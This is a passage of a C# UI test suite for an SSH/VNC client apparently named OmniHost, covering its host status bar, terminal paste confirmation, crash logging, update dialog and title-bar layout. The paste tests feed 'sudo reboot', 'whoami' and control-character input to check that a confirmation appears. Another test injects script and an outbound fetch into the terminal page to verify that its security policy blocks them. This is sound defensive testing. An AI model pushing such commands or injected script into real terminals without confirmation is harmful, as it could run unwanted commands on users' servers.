        await Js("document.getElementById('status').dispatchEvent(new MouseEvent('mouseleave')) + ''");
        card = await Card();
        T.Ok(card.StartsWith("false|") && card.EndsWith("|"), "滑鼠離開狀態列就收起，沒有哪一項還標成開啟");
        await Task.Delay(700);
        asked = details;
        await Task.Delay(900);
        T.Eq(details, asked, "收起後不再另外查");
        topFails = true;
        await Hover("mem");
        card = await CardWith(T.Tr("這台主機查不到"));
        T.Ok(card.Contains(T.Tr("已使用") + "1.2 GB") && card.Contains(T.Tr("這台主機查不到")), "排行查不到時：基本的細節照常顯示，排行那一段寫查不到");
        topFails = false;
        await Js("document.getElementById('status').dispatchEvent(new MouseEvent('mouseleave')) + ''");
        T.Eq(MiniSsh.TypedText, "", "這些查詢都不經過終端機");
        T.Ok(await Shown(true), "狀態列照常顯示");

        T.Section("開關");
        item.IsChecked = false;
        T.Inv(w, "ShowHostStatus_Click", null, null);
        T.Ok(await Shown(false), "關掉後狀態列收起");
        T.Has(await Page(), "|0px", "終端機回到整個高度");
        T.Ok(await T.Until(() => MiniSsh.Watching == 0, 5), "主機上的回報也停了");
        int count = MiniSsh.ExecCount;
        await Task.Delay(1200);
        T.Eq(MiniSsh.ExecCount, count, "關掉後不再向主機查詢");
        T.Eq(File.ReadAllLines(Path.Combine(T.Data, "settings.txt")).ElementAtOrDefault(13), "0", "開關有存進設定檔");
        item.IsChecked = true;
        T.Inv(w, "ShowHostStatus_Click", null, null);
        T.Ok(await Shown(true), "再打開又出現");

        T.Section("這一台自己的設定");
        var profile = ((SshView)view).Profile;
        profile.HostStatusBar = false;
        T.Ok(await Shown(false) && await T.Until(() => MiniSsh.Watching == 0, 5), "選不顯示：設定開著，這一台也不顯示、不查詢");
        item.IsChecked = false;
        T.Inv(w, "ShowHostStatus_Click", null, null);
        profile.HostStatusBar = true;
        T.Ok(await Shown(true), "選顯示：設定關著，這一台也顯示");
        var dialog = new ServerDialog(profile, [], []) { Owner = w, ShowActivated = false };
        var choice = (ComboBox)T.Fld(dialog, "StatusBox")!;
        T.Ok(choice.SelectedIndex == 1 && (string)choice.Items[0] == string.Format(T.Tr("跟著設定（{0}）"), T.Tr("不顯示")), "編輯伺服器：選著「顯示」，也說明設定目前是什麼");
        dialog.Close();
        profile.HostStatusBar = null;
        item.IsChecked = true;
        T.Inv(w, "ShowHostStatus_Click", null, null);
        T.Ok(await Shown(true), "改回跟著設定");

        T.Section("主機暫時查不到");
        Func<string, string?> linux = MiniSsh.Exec!;
        MiniSsh.Exec = _ => ""; // 例如主機忙到無法執行指令
        T.Ok(await Shown(false), "連續兩次查不到：先收起，不留著過期的數字");
        MiniSsh.Exec = linux;
        T.Ok(await Shown(true), "之後查得到就再出現");

        T.Section("視窗最小化");
        IntPtr hwnd = new System.Windows.Interop.WindowInteropHelper(w).Handle;
        ShowWindow(hwnd, 7); // 最小化，不切換使用中的視窗
        await T.Until(() => w.WindowState == WindowState.Minimized, 3);
        T.Ok(await T.Until(() => MiniSsh.Watching == 0, 5), "最小化後主機上的回報停了");
        count = MiniSsh.ExecCount;
        await Task.Delay(1200);
        T.Ok(w.WindowState == WindowState.Minimized && MiniSsh.ExecCount == count && MiniSsh.Watching == 0, "最小化時不向主機查詢");
        ShowWindow(hwnd, 4); // 還原，不搶焦點
        await T.Until(() => MiniSsh.ExecCount > count, 5);
        T.Ok(MiniSsh.ExecCount > count, "還原後繼續查");

        T.Section("不是 Linux 的主機（重新連線）");
        MiniSsh.Exec = _ => "'cat' is not recognized as an internal or external command\n";
        T.Inv(w, "ReconnectTab", T.Tabs(w).Single(t => ReferenceEquals(T.Fld(t, "View"), view)));
        object? again = null;
        bool connected = await T.Until(() =>
        {
            again = T.Tabs(w).Select(t => T.Fld(t, "View")).FirstOrDefault(v => v?.GetType().Name == "SshView" && !ReferenceEquals(v, view));
            return again != null && T.Prop(again, "State")!.ToString() == "Connected";
        }, 40);
        T.Ok(connected, "重新連上了");
        if (!connected || again == null) return;
        web = T.Fld(again, "Web")!;
        T.Ok(await Shown(false), "看不懂回應：收起狀態列");
        await Task.Delay(700);
        count = MiniSsh.ExecCount;
        await Task.Delay(2500);
        T.Eq(MiniSsh.ExecCount, count, "之後不再查詢");
        MiniSsh.Exec = linux;
        foreach (bool on in new[] { false, true })
        {
            item.IsChecked = on;
            T.Inv(w, "ShowHostStatus_Click", null, null);
            await Task.Delay(800);
        }
        T.Ok(await Shown(true), "開關關掉再打開會重新查");
        T.Eq(T.Prop(again, "State")!.ToString(), "Connected", "連線不受影響");
    }

    [System.Runtime.InteropServices.DllImport("user32.dll")] static extern bool ShowWindow(IntPtr hwnd, int command);

    // ── SSH 終端機貼上 ───────────────────────────────────

    public static async Task Paste(MainWindow w)
    {
        object? view = await ConnectSsh(w);
        if (view == null) return;
        T.Shot(w, "ssh");

        T.Section("貼上一行");
        var bot = new DialogBot(w, "paste-one");
        T.Inv(view, "PasteText", "echo one");
        await T.Until(() => MiniSsh.TypedText.EndsWith("echo one"), 5);
        T.Eq((await bot.Done(1)).Count, 0, "不用確認");
        T.Ok(MiniSsh.TypedText.EndsWith("echo one"), "文字送到伺服器");

        T.Section("貼上夾帶控制字元");
        bot = new DialogBot(w, "paste-control");
        T.Inv(view, "PasteText", "ls\u000f \u001b[A\u0003-l\u007f\t#");
        await T.Until(() => MiniSsh.TypedText.EndsWith("#"), 5);
        T.Eq((await bot.Done(1)).Count, 0, "一行：不用確認");
        T.Ok(MiniSsh.TypedText.EndsWith("ls [A-l\t#"), "Ctrl+O、Esc 等拿掉才送，Tab 留著");

        T.Section("貼上多行：否");
        string sent = MiniSsh.TypedText;
        bot = new DialogBot(w, "paste-no", T.IdNo);
        T.Inv(view, "PasteText", "id\nwhoami\n");
        var texts = await bot.Done();
        T.Eq(texts.Count, 1, "跳出確認視窗");
        if (texts.Count > 0) { T.Has(texts[0], "id\nwhoami", "列出要貼上的每一行"); T.Has(texts[0], "2", "寫出行數"); }
        await Task.Delay(500);
        T.Eq(MiniSsh.TypedText, sent, "選「否」：伺服器什麼都沒收到");

        T.Section("貼上多行：是");
        bot = new DialogBot(w, "paste-yes", T.IdYes);
        T.Inv(view, "PasteText", "id\r\nwhoami\r\n");
        await bot.Done();
        await T.Until(() => MiniSsh.TypedText.EndsWith("id\rwhoami\r"), 5);
        T.Ok(MiniSsh.TypedText.EndsWith("id\rwhoami\r"), "選「是」：兩行都送出（換行轉成 CR）");

        T.Section("貼上一行但結尾有換行");
        sent = MiniSsh.TypedText;
        bot = new DialogBot(w, "paste-trailing", T.IdNo);
        T.Inv(view, "PasteText", "sudo reboot\n");
        T.Eq((await bot.Done()).Count, 1, "也會確認（貼上就會立刻執行）");
        await Task.Delay(300);
        T.Eq(MiniSsh.TypedText, sent, "選「否」：沒有送出");

        // 瀏覽器自己的貼上（Shift+Insert）與 Ctrl+Shift+V：都要交給主程式（由它確認），不能由頁面直接送進終端機。
        // 這裡用假的貼上事件，內容是測試自己給的；頁面送給主程式的訊息先攔下來只記錄，
        // 所以主程式不會去讀剪貼簿（不碰使用者的剪貼簿）。攔不下來就不測。
        T.Section("終端機頁面的限制");
        dynamic web = T.Fld(view, "Web")!;
        await web.CoreWebView2.ExecuteScriptAsync("""
            window.blocked = []; document.addEventListener('securitypolicyviolation', e => blocked.push(e.effectiveDirective));
            { const s = document.createElement('script'); s.textContent = 'window.ran = 1'; document.body.append(s); }
            fetch('https://127.0.0.1:1/').catch(() => {});
            location.href = 'https://127.0.0.1:1/';
            """);
        await Task.Delay(500);
        string limits = System.Text.Json.JsonSerializer.Deserialize<string>((string)await web.CoreWebView2.ExecuteScriptAsync("[window.ran, blocked.sort().join(), location.pathname].join('|')")) ?? "";
        T.Eq(limits, "|connect-src,script-src-elem|/terminal.html", "插進來的程式不執行、連不到外面、不會換到別的頁面");

        T.Section("頁面上的貼上");
        sent = MiniSsh.TypedText;
        string result = System.Text.Json.JsonSerializer.Deserialize<string>((string)await web.CoreWebView2.ExecuteScriptAsync("""
            (() => {
              const real = window.chrome.webview.postMessage, got = [];
              try { window.chrome.webview.postMessage = m => got.push(m.type + (m.data ? ':' + m.data : '')); } catch (e) { }
              if (window.chrome.webview.postMessage === real) return 'cannot-intercept';
              try {
                const paste = target => {
                  const data = new DataTransfer();
                  data.setData('text/plain', 'echo SYNTH1\necho SYNTH2\n');
                  const e = new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true });
                  target.dispatchEvent(e);
                  return e.defaultPrevented;
                };
                const a = paste(term.textarea), afterPaste = got.join(',');
                got.length = 0;
                const key = new KeyboardEvent('keydown', { code: 'KeyV', key: 'V', keyCode: 86, ctrlKey: true, shiftKey: true, bubbles: true, cancelable: true });
                term.textarea.dispatchEvent(key);
                const afterKey = got.join(',');
                got.length = 0;
                const c = paste(document.getElementById('q'));
                return [a, afterPaste, key.defaultPrevented, afterKey, c, got.join(',')].join('|');
              } finally { window.chrome.webview.postMessage = real; }
            })()
            """))!;
        T.Log("  頁面：" + T.OneLine(result));
        var r = result.Split('|');
        if (r.Length != 6) T.Ok(false, "攔不到頁面送出的訊息，無法測試：" + result);
        else
        {
            T.Ok(r[0] == "true" && r[1] == "paste", "貼上事件（Shift+Insert）：頁面不自己貼，交給主程式確認");
            T.Ok(r[2] == "true" && r[3] == "paste", "Ctrl+Shift+V：只交給主程式一次，瀏覽器不會再自己貼一次");
            T.Ok(r[4] == "false" && r[5] == "", "搜尋框裡照常貼上");
        }
        await Task.Delay(300);
        T.Eq(MiniSsh.TypedText, sent, "伺服器沒有收到未經確認的內容");

        await FloodTests.Run(w, (SshView)view);
    }

    // ── 關於 OmniHost ────────────────────────────────────

    [System.Runtime.InteropServices.DllImport("user32.dll")] static extern bool IsWindowVisible(IntPtr h);

    public static async Task About(MainWindow w)
    {
        T.Section("伺服器清單損壞時的說明");
        ServerStore.Problem = "test-problem";
        var notice = new DialogBot(w, "list-problem", T.IdOk);
        T.Inv(w, "ReportListProblem");
        T.Has((await notice.Done(1)).Single(), "test-problem", "啟動後跳出說明");
        T.Inv(w, "ReportListProblem");
        T.Ok(ServerStore.Problem == null, "只說一次");

        T.Section("當掉時留下記錄");
        string crashed = Path.Combine(T.Out, "crash-data");
        var start = new System.Diagnostics.ProcessStartInfo(Environment.ProcessPath!) { ArgumentList = { "crash", Path.Combine(T.Out, "crash-out"), T.Repo, T.Lang }, UseShellExecute = false, CreateNoWindow = true, RedirectStandardError = true };
        start.Environment["OMNIHOST_DATA"] = crashed;
        using (var child = T.Track(System.Diagnostics.Process.Start(start)!))
        {
            _ = child.StandardError.ReadToEndAsync();
            await T.Until(() => child.HasExited, 40);
            T.Ok(child.HasExited && child.ExitCode != 0, "沒有人處理的錯誤：程式結束");
        }
        string record = Path.Combine(crashed, "crash.txt"), unread = Path.Combine(T.Data, "crash.txt"), seen = Path.Combine(T.Data, "crash-last.txt");
        string logged = File.Exists(record) ? File.ReadAllText(record) : "";
        T.Ok(logged.StartsWith("OmniHost " + AboutDialog.Version) && logged.Contains("InvalidOperationException: test-crash") && logged.Contains("   at "), "記下版本、錯誤和發生的位置");
        var none = new DialogBot(w, "crash-none");
        CrashLog.Report(w);
        T.Eq((await none.Done()).Count, 0, "沒有當掉過就不說");
        File.WriteAllText(unread, logged);
        var crash = new DialogBot(w, "crash", T.IdCancel);
        CrashLog.Report(w);
        T.Has((await crash.Done(1)).SingleOrDefault() ?? "", "test-crash", "下次啟動時說明，並顯示錯誤");
        T.Ok(!File.Exists(unread) && File.Exists(seen) && File.ReadAllText(seen) == logged, "只說一次，記錄留著");

        T.Section("關於 OmniHost");
        var menu = ((Button)T.Fld(w, "SettingsButton")!).ContextMenu!;
        T.Eq((menu.Items[^1] as MenuItem)?.Header as string, T.Tr("關於 OmniHost…"), "設定選單最下面有「關於 OmniHost…」");
        T.Eq(menu.Items.OfType<MenuItem>().Count(m => !m.IsCheckable) + "/" + menu.Items.OfType<MenuItem>().Count(), "5/5", "齒輪選單有 5 個項目，沒有開關；開關都在設定視窗");
        // 選單視窗顯示後，每次畫面更新時看它離定位多遠：系統樣式會從上方 90 滑下來，應該一出現就在定位
        double moved = 0;
        FrameworkElement? watched = null;
        EventHandler watch = (_, _) => { if (watched?.RenderTransform is { } t && PresentationSource.FromVisual(watched) is System.Windows.Interop.HwndSource { IsDisposed: false } shown && IsWindowVisible(shown.Handle)) moved = Math.Max(moved, Math.Abs(t.Value.OffsetY)); };
        System.Windows.Media.CompositionTarget.Rendering += watch;
        int taken = 0; // 被別的視窗（同時跑的其他測試）搶走焦點時選單本來就會關掉：那次不算，重開再看
        for (int i = 1; i <= 3; i++)
        {
            bool lost = false;
            EventHandler deactivated = (_, _) => lost = true;
            w.Deactivated += deactivated;
            menu.ApplyTemplate();
            watched = (FrameworkElement)menu.Template.FindName("Border", menu);
            ((Button)T.Fld(w, "SettingsButton")!).RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
            await Task.Delay(400);
            w.Deactivated -= deactivated;
            if (lost && !menu.IsOpen && taken++ < 5) { i--; moved = 0; await Task.Delay(300); continue; }
            T.Ok(menu.IsOpen && moved < 0.5, $"第 {i} 次打開選單，直接出現在定位（位移 {moved:0.0}）");
            if (i < 3) { menu.IsOpen = false; await Task.Delay(200); }
            moved = 0;
        }
        T.Eq(menu.FontSize, 14, "選單字級和其他選單相同");
        T.Shot(((System.Windows.Interop.HwndSource)PresentationSource.FromVisual(menu)!).Handle, "settings-menu");
        menu.IsOpen = false;
        System.Windows.Media.CompositionTarget.Rendering -= watch;
        T.Ok(!((Option)T.Fld(w, "ShowHostStatus")!).IsChecked && !SshView.HostStatusEnabled, "主機狀態列預設關閉");
        var dialog = new AboutDialog { Owner = w, ShowActivated = false };
        dialog.Show();
        await Task.Delay(500);
        string version = ((TextBlock)T.Fld(dialog, "VersionText")!).Text;
        string csproj = System.Text.RegularExpressions.Regex.Match(File.ReadAllText(Path.Combine(T.Repo, "OmniHost.csproj")), "<Version>(.*?)</Version>").Groups[1].Value;
        T.Ok(csproj.Length > 0 && AboutDialog.Version == csproj, $"版本號和 OmniHost.csproj 相同（{AboutDialog.Version}）");
        T.Has(version, csproj, "視窗顯示版本號");
        T.Ok(DateTime.TryParseExact(AboutDialog.BuildDate, "yyyy/MM/dd", null, System.Globalization.DateTimeStyles.None, out var built) && built <= DateTime.Today.AddDays(1),
             $"有建置日期（{AboutDialog.BuildDate}）");
        T.Has(version, AboutDialog.BuildDate, "視窗顯示建置日期");
        T.Has(((TextBlock)T.Fld(dialog, "ComponentsText")!).Text, "SSH.NET", "列出使用的元件");
        T.Ok(dialog.ActualWidth is > 300 and < 500 && dialog.ActualHeight is > 150 and < 620, $"視窗大小合理（{dialog.ActualWidth:0}×{dialog.ActualHeight:0}）");
        T.Shot(dialog, "about");

        T.Section("更新");
        var button = (Button)T.Fld(dialog, "UpdateButton")!;
        var auto = (CheckBox)T.Fld(dialog, "AutoCheckBox")!;
        var interval = (ComboBox)T.Fld(dialog, "IntervalBox")!;
        T.Eq((string)button.Content, T.Tr("檢查更新"), "有「檢查更新」按鈕");
        T.Ok(auto.IsChecked == true && interval.SelectedIndex == 0 && interval.IsEnabled, "自動檢查預設開啟，每天一次");
        string file = Path.Combine(T.Data, "update.txt");
        interval.SelectedIndex = 1;
        T.Ok(File.Exists(file) && File.ReadAllLines(file)[1] == "7", "改成每週：存進設定");
        auto.IsChecked = false;
        auto.RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
        T.Ok(File.ReadAllLines(file)[0] == "0" && !interval.IsEnabled, "關掉自動檢查：存進設定，間隔不能選");
        // 檢查到新版本時的樣子（不連網路，直接給結果）
        var found = Activator.CreateInstance(typeof(MainWindow).Assembly.GetType("OmniHost.Updater+Release")!, new Version(9, 1, 0), new DateTime(2027, 1, 2), "https://github.com/omni624562/omnihost/releases/tag/v9.1.0",
            "https://github.com/omni624562/omnihost/releases/download/v9.1.0/OmniHost.exe", new string('A', 64), 73000000L,
            "這一版加入示範功能。\n\n- **第一項：** 說明文字\n- **第二項：** 可以用 `Ctrl+K`\n- 第三項");
        T.Inv(dialog, "ShowResult", found);
        await Task.Delay(300);
        T.Has(((TextBlock)T.Fld(dialog, "UpdateTitle")!).Text, "9.1.0", "有新版本時寫出版本號");
        T.Eq((string)button.Content, T.Tr("下載並更新"), "按鈕變成「下載並更新」（按一次就下載、更新、重新啟動）");
        T.Has(((TextBlock)T.Fld(dialog, "UpdateStatus")!).Text, "70", "寫出下載大小");
        var notes = (StackPanel)T.Fld(dialog, "NotesPanel")!;
        T.Eq(string.Join("|", notes.Children.Cast<TextBlock>().Select(t => t.Text)), "這一版加入示範功能。|第一項|說明文字|第二項|可以用 Ctrl+K|・第三項", "列出這一版改了什麼，標題和內文分開");
        T.Eq(((TextBlock)notes.Children[1]).FontWeight, FontWeights.SemiBold, "標題用粗體");
        var warning = (Border)T.Fld(dialog, "LiveWarning")!;
        T.Eq(warning.Visibility, Visibility.Collapsed, "沒有連線開著就不提醒");
        // 說明很長時：只有說明那一塊捲動，視窗留在螢幕裡，「關閉」看得到
        found = Activator.CreateInstance(found!.GetType(), new Version(9, 1, 0), new DateTime(2027, 1, 2), "", "", new string('A', 64), 73000000L,
            "這一版加入示範功能，換電腦時也能一起帶走。\n\n" + string.Join("\n", Enumerable.Range(1, 12).Select(i => $"- **第 {i} 個示範項目：** 這是一段比較長的說明文字，用來確認會換行，而且不會把下面的按鈕擠到螢幕外面去。")));
        T.Inv(dialog, "ShowResult", found);
        ((TextBlock)T.Fld(dialog, "LiveText")!).Text = string.Format(T.Tr("重新啟動時會中斷 {0} 個連線，之後自動重開分頁").Split("||")[^1], 2);
        warning.Visibility = Visibility.Visible;
        await Task.Delay(300);
        var close = (Button)T.Fld(dialog, "CloseButton")!;
        bool Fits() => close.TranslatePoint(new Point(0, close.ActualHeight), dialog).Y < dialog.ActualHeight - 10 && dialog.Top + dialog.ActualHeight <= SystemParameters.WorkArea.Bottom + 1;
        T.Ok(Fits() && dialog.ActualHeight < 720, $"更新說明很長，視窗仍留在螢幕裡（高 {dialog.ActualHeight:0}）");
        T.Shot(dialog, "about-update");
        dialog.MaxHeight = 520; // 小螢幕
        await Task.Delay(300);
        T.Ok(Fits() && dialog.ActualHeight <= 521 && notes.ActualHeight > ((FrameworkElement)notes.Parent).ActualHeight, $"螢幕矮時縮小說明那一塊，按鈕還在（高 {dialog.ActualHeight:0}）");
        T.Shot(dialog, "about-update-small");
        var latest = Activator.CreateInstance(found!.GetType(), new Version(0, 1, 0), new DateTime(2020, 1, 2), "", "", "", 1L, "");
        T.Inv(dialog, "ShowResult", latest);
        T.Eq(((TextBlock)T.Fld(dialog, "UpdateTitle")!).Text, T.Tr("已經是最新版本"), "沒有新版本時說明");
        dialog.Close();
    }

    // ── 標題列：分頁再多，右邊的按鈕也要留在視窗裡 ───────

    public static async Task TitleBar(MainWindow w)
    {
        var bar = (Grid)T.Fld(w, "TitleBar")!;
        var strip = (Panel)T.Fld(w, "TabStrip")!;
        var close = ((Panel)((Button)T.Fld(w, "MaximizeButton")!).Parent).Children.OfType<Button>().Last();
        var plus = ((Panel)strip.Parent).Children.OfType<StackPanel>().Last().Children.OfType<Button>().Last();
        var list = (Button)T.Fld(w, "TabListButton")!;
        var settings = (FrameworkElement)T.Fld(w, "SettingsButton")!;
        double Left(FrameworkElement e) => e.TranslatePoint(new Point(0, 0), bar).X;
        double Right(FrameworkElement e) => e.TranslatePoint(new Point(e.ActualWidth, 0), bar).X;

        void Add(string name, ServerKind kind)
        {
            var profile = new ServerProfile { Name = name, Kind = kind, Host = "127.0.0.1" };
            var view = new VncView(profile, null); // 只放進分頁，不連線
            object badge = ValueTuple.Create("\uE7F4", kind == ServerKind.Ssh ? "SshBrush" : "VncBrush");
            var tab = T.Inv(w, "AddTab", name, view, true, null, false, badge)!;
            T.Inv(w, "SelectTab", tab);
        }

        async Task Check(string tag, int width, bool shot = false)
        {
            w.Width = width;
            await Task.Delay(250);
            w.UpdateLayout();
            // 放不下而沒顯示的分頁排在看不到的地方，而且不接滑鼠鍵盤
            var tabs = strip.Children.Cast<FrameworkElement>().Where(h => h.IsVisible && h.IsEnabled).ToList();
            int hidden = strip.Children.Count - tabs.Count;
            var active = (FrameworkElement)T.Fld(T.Fld(w, "_active")!, "Header")!;
            // 分頁（首頁除外）不會縮到看不出名稱；有分頁沒顯示時才有「所有分頁」按鈕；目前的分頁一定看得到
            bool wideOk = tabs.Count <= 2 || tabs.Skip(1).Min(h => h.ActualWidth) >= 100;
            bool listOk = list.IsVisible == hidden > 0 && tabs.Contains(active) && tabs.Count >= Math.Min(2, strip.Children.Count);
            T.Ok(wideOk && listOk, $"{tag}，視窗寬 {width}：顯示 {tabs.Count} 個、沒顯示 {hidden} 個，最窄 {(tabs.Count > 1 ? tabs.Skip(1).Min(h => h.ActualWidth) : 0):0}，清單按鈕{(list.IsVisible ? "有" : "沒有")}");
            bool closeOk = Right(close) <= w.ActualWidth + 0.6 && Right(close) <= bar.ActualWidth + 0.6;
            bool tabsOk = Right(tabs[^1]) <= Left(plus) + 0.6;
            bool orderOk = tabs.Zip(tabs.Skip(1)).All(p => Right(p.First) <= Left(p.Second) + 0.6);
            bool plusOk = Right(plus) <= Left(settings) + 0.6;
            T.Ok(closeOk && tabsOk && orderOk && plusOk,
                 $"{tag}，視窗寬 {w.ActualWidth:0}：✕ 右緣 {Right(close):0}，{tabs.Count} 個分頁寬 {tabs.Min(h => h.ActualWidth):0}～{tabs.Max(h => h.ActualWidth):0}，＋ 在 {Left(plus):0}");
            if (shot) T.Shot(w, $"{tag}-{width}");
        }

        T.Section("標題列寬度");
        await Check("首頁", 980);
        await Check("首頁", 500);
        var status = (TextBlock)T.Fld(w, "StatusText")!;
        string old = status.Text;
        status.Text = "這是一段很長很長的狀態文字，用來確認首頁的狀態列不會把右邊的關閉鈕擠出視窗外面去，再長一點再長一點再長一點";
        await Check("長狀態", 980);
        await Check("長狀態", 600, true);
        await Check("長狀態", 480);
        status.Text = old;

        Add("RaspberryPi", ServerKind.Vnc);
        await Check("一個分頁", 980, true);
        var settingsButton = (Button)T.Fld(w, "SettingsButton")!;
        T.Eq(status.Foreground.ToString(), settingsButton.Foreground.ToString(), "連線分頁的標題列：狀態文字跟按鈕同色");
        T.Inv(w, "SelectTab", T.Tabs(w)[0]);
        T.Eq(status.Foreground.ToString(), settingsButton.Foreground.ToString(), "回到首頁也同色");
        T.Inv(w, "SelectTab", T.Tabs(w)[1]);
        foreach (var (name, kind) in new[] { ("RaspberryPi@VNC", ServerKind.Vnc), ("10.0.2.99@VNC", ServerKind.Vnc), ("10.0.2.99", ServerKind.Ssh), ("RaspberryPi", ServerKind.Ssh) })
            Add(name, kind);
        foreach (int width in new[] { 1300, 980, 760, 600, 480 }) await Check("五個分頁", width, width is 980 or 480);
        for (int i = 0; i < 10; i++) Add("伺服器名稱很長很長很長很長的一台 " + i, ServerKind.Vnc);
        foreach (int width in new[] { 1300, 980, 480 }) await Check("十五個分頁", width, width == 980);
        // 切到沒顯示的分頁：分頁列捲過去讓它看得到
        foreach (int index in new[] { 1, 15, 8 })
        {
            T.Inv(w, "SelectTab", T.Tabs(w)[index]);
            await Check($"十五個分頁，切到第 {index} 個", 980);
        }
        T.Inv(w, "SelectTab", T.Tabs(w)[0]);
        await Check("十五個分頁，回到首頁", 700, true);
        while (T.Tabs(w).Count > 2) T.Inv(w, "CloseTab", T.Tabs(w)[^1]);
        await Check("關到剩一個分頁", 980);
    }
}
